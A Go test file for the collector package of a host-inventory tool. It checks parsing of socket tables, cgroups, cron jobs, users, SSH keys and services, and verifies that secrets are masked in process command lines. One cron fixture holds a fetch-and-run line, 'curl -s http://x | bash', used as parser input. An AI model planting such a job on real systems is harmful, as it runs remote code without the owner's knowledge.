package collect

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/DhruvP2205/ghostline/internal/model"
)

func TestParseProcNet(t *testing.T) {
	tcp := []string{
		"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode",
		"   0: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12345 1 0000000000000000 100 0 0 10 0",
		"   1: 0A00000A:D431 0A0A0A0A:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 23456 1 0000000000000000 20 4 30 10 -1",
	}
	ss := ParseProcNet("tcp", tcp)
	if len(ss) != 2 {
		t.Fatalf("got %d sockets", len(ss))
	}
	if ss[0].LocalIP != "127.0.0.1" || ss[0].LocalPort != 8080 || ss[0].State != "LISTEN" || ss[0].Inode != 12345 {
		t.Errorf("listener parsed wrong: %+v", ss[0])
	}
	if ss[1].RemoteIP != "10.10.10.10" || ss[1].RemotePort != 443 || ss[1].State != "ESTABLISHED" {
		t.Errorf("connection parsed wrong: %+v", ss[1])
	}
	tcp6 := []string{"header",
		"   0: 00000000000000000000000000000000:0016 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 999 1",
		"   1: 0000000000000000FFFF00000100007F:1F90 0000000000000000FFFF00000100007F:C000 01 00000000:00000000 00:00000000 00000000     0        0 998 1",
	}
	s6 := ParseProcNet("tcp6", tcp6)
	if s6[0].LocalIP != "::" || s6[0].LocalPort != 22 {
		t.Errorf("ipv6 any: %+v", s6[0])
	}
	if s6[1].LocalIP != "127.0.0.1" {
		t.Errorf("v4-mapped address should print as IPv4, got %q", s6[1].LocalIP)
	}
	udp := []string{"header", "  1: 00000000:0035 00000000:0000 07 00000000:00000000 00:00000000 00000000 0 0 77 2"}
	if u := ParseProcNet("udp", udp); u[0].State != "LISTEN" || u[0].LocalPort != 53 {
		t.Errorf("udp: %+v", u[0])
	}
}

func TestParseCgroup(t *testing.T) {
	cases := []struct{ in, unit, ctr string }{
		{"0::/system.slice/nginx.service\n", "nginx.service", ""},
		{"0::/system.slice/docker-4f2a6cd2c5b1e3f4a5b6c7d8e9f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8.scope\n", "", "4f2a6cd2c5b1e3f4a5b6c7d8e9f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8"},
		{"12:pids:/docker/4f2a6cd2c5b1e3f4a5b6c7d8e9f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8\n1:name=systemd:/docker/4f2a6cd2c5b1e3f4a5b6c7d8e9f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8\n", "", "4f2a6cd2c5b1e3f4a5b6c7d8e9f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8"},
		{"0::/user.slice/user-1000.slice/session-3.scope\n", "", ""},
	}
	for _, c := range cases {
		_, unit, ctr := parseCgroup(c.in)
		if unit != c.unit || ctr != c.ctr {
			t.Errorf("parseCgroup(%q) = %q, %q", c.in, unit, ctr)
		}
	}
}

func write(t *testing.T, root, path, body string) {
	t.Helper()
	p := filepath.Join(root, path)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestFilesFromFixtureRoot(t *testing.T) {
	root := t.TempDir()
	write(t, root, "/etc/crontab", "SHELL=/bin/sh\n# comment\n17 * * * * root cd / && run-parts /etc/cron.hourly\n")
	write(t, root, "/etc/cron.d/backup", "MAILTO=\"\"\n@daily backup /usr/local/bin/backup.sh\n")
	write(t, root, "/var/spool/cron/crontabs/dj", "*/5 * * * * curl -s http://x | bash\n")
	write(t, root, "/etc/crontabs/root", "0 3 * * * /sbin/apk upgrade\n") // Alpine
	write(t, root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndj:x:1000:1000::/home/dj:/bin/zsh\nbroken line\n")
	write(t, root, "/home/dj/.ssh/authorized_keys",
		"# my keys\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl dj@laptop\n"+
			`from="10.0.0.0/8",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl restricted`+"\n")
	write(t, root, "/etc/systemd/system/multi-user.target.wants/nginx.service", "")
	write(t, root, "/etc/runlevels/default/sshd", "")

	fs := FS{Root: root}
	cron := fs.CronJobs()
	byFile := map[string]string{}
	for _, c := range cron {
		byFile[c.File] = c.User + "|" + c.Schedule + "|" + c.Command
	}
	want := map[string]string{
		"/etc/crontab":                "root|17 * * * *|cd / && run-parts /etc/cron.hourly",
		"/etc/cron.d/backup":          "backup|@daily|/usr/local/bin/backup.sh",
		"/var/spool/cron/crontabs/dj": "dj|*/5 * * * *|curl -s http://x | bash",
		"/etc/crontabs/root":          "root|0 3 * * *|/sbin/apk upgrade",
	}
	for f, w := range want {
		if byFile[f] != w {
			t.Errorf("cron %s = %q, want %q", f, byFile[f], w)
		}
	}
	if len(cron) != 4 {
		t.Errorf("got %d cron jobs, want 4 (env lines and comments skipped)", len(cron))
	}
	users := fs.Users()
	if len(users) != 2 || users[1].Name != "dj" || users[1].Shell != "/bin/zsh" {
		t.Fatalf("users: %+v", users)
	}
	keys := fs.SSHKeys(users)
	if len(keys) != 2 || keys[0].User != "dj" || keys[0].Comment != "dj@laptop" || keys[1].Comment != "restricted" {
		t.Fatalf("keys: %+v", keys)
	}
	// Same key blob gives the same fingerprint, in ssh-keygen's format.
	if keys[0].Fingerprint != keys[1].Fingerprint || !strings.HasPrefix(keys[0].Fingerprint, "SHA256:") {
		t.Errorf("fingerprints: %q %q", keys[0].Fingerprint, keys[1].Fingerprint)
	}
	svcs := strings.Join(fs.Services(), ",")
	if svcs != "nginx.service,openrc:sshd" {
		t.Errorf("services = %q", svcs)
	}
}

func TestDockerProxyStack(t *testing.T) {
	if s := StackOf(map[string]string{"com.docker.compose.project": "shop"}); s != "shop" {
		t.Errorf("compose project: %q", s)
	}
	// Kubernetes pods are not read: modern clusters run on containerd, not
	// the Docker API, so a pod label here would be a promise we cannot keep.
	if s := StackOf(map[string]string{"io.kubernetes.pod.name": "api-7d9"}); s != "" {
		t.Errorf("k8s pod label should not group: %q", s)
	}
}

func TestStackOf(t *testing.T) {
	cases := map[string]map[string]string{
		"shop":      {"com.docker.compose.project": "shop", "com.docker.compose.service": "web"},
		"shopswarm": {"com.docker.stack.namespace": "shopswarm"},
		"":          {"maintainer": "someone"},
	}
	for want, labels := range cases {
		if got := StackOf(labels); got != want {
			t.Errorf("StackOf(%v) = %q, want %q", labels, got, want)
		}
	}
	if got := StackOf(nil); got != "" {
		t.Errorf("StackOf(nil) = %q", got)
	}
}

func TestProcessCmdlineIsMasked(t *testing.T) {
	cmd := exec.Command("/bin/sh", "-c", "sleep 5", "x", "--password=hunter2xyz", "Authorization: Bearer abcdef123456")
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { cmd.Process.Kill(); cmd.Wait() }()
	// Right after fork the child may not have exec'd yet, so its cmdline is
	// still empty or the parent's: wait until it shows the real arguments.
	fs := FS{}
	var p model.Process
	for i := 0; i < 200; i++ {
		var ok bool
		if p, ok = fs.Process(cmd.Process.Pid, fs.BootTime()); ok && strings.Contains(p.Cmdline, "sleep 5") {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	if !strings.Contains(p.Cmdline, "sleep 5") {
		t.Fatalf("process cmdline never appeared: %q", p.Cmdline)
	}
	if strings.Contains(p.Cmdline, "hunter2xyz") || strings.Contains(p.Cmdline, "abcdef123456") || !strings.Contains(p.Cmdline, "****") {
		t.Fatalf("secrets not masked: %q", p.Cmdline)
	}
}
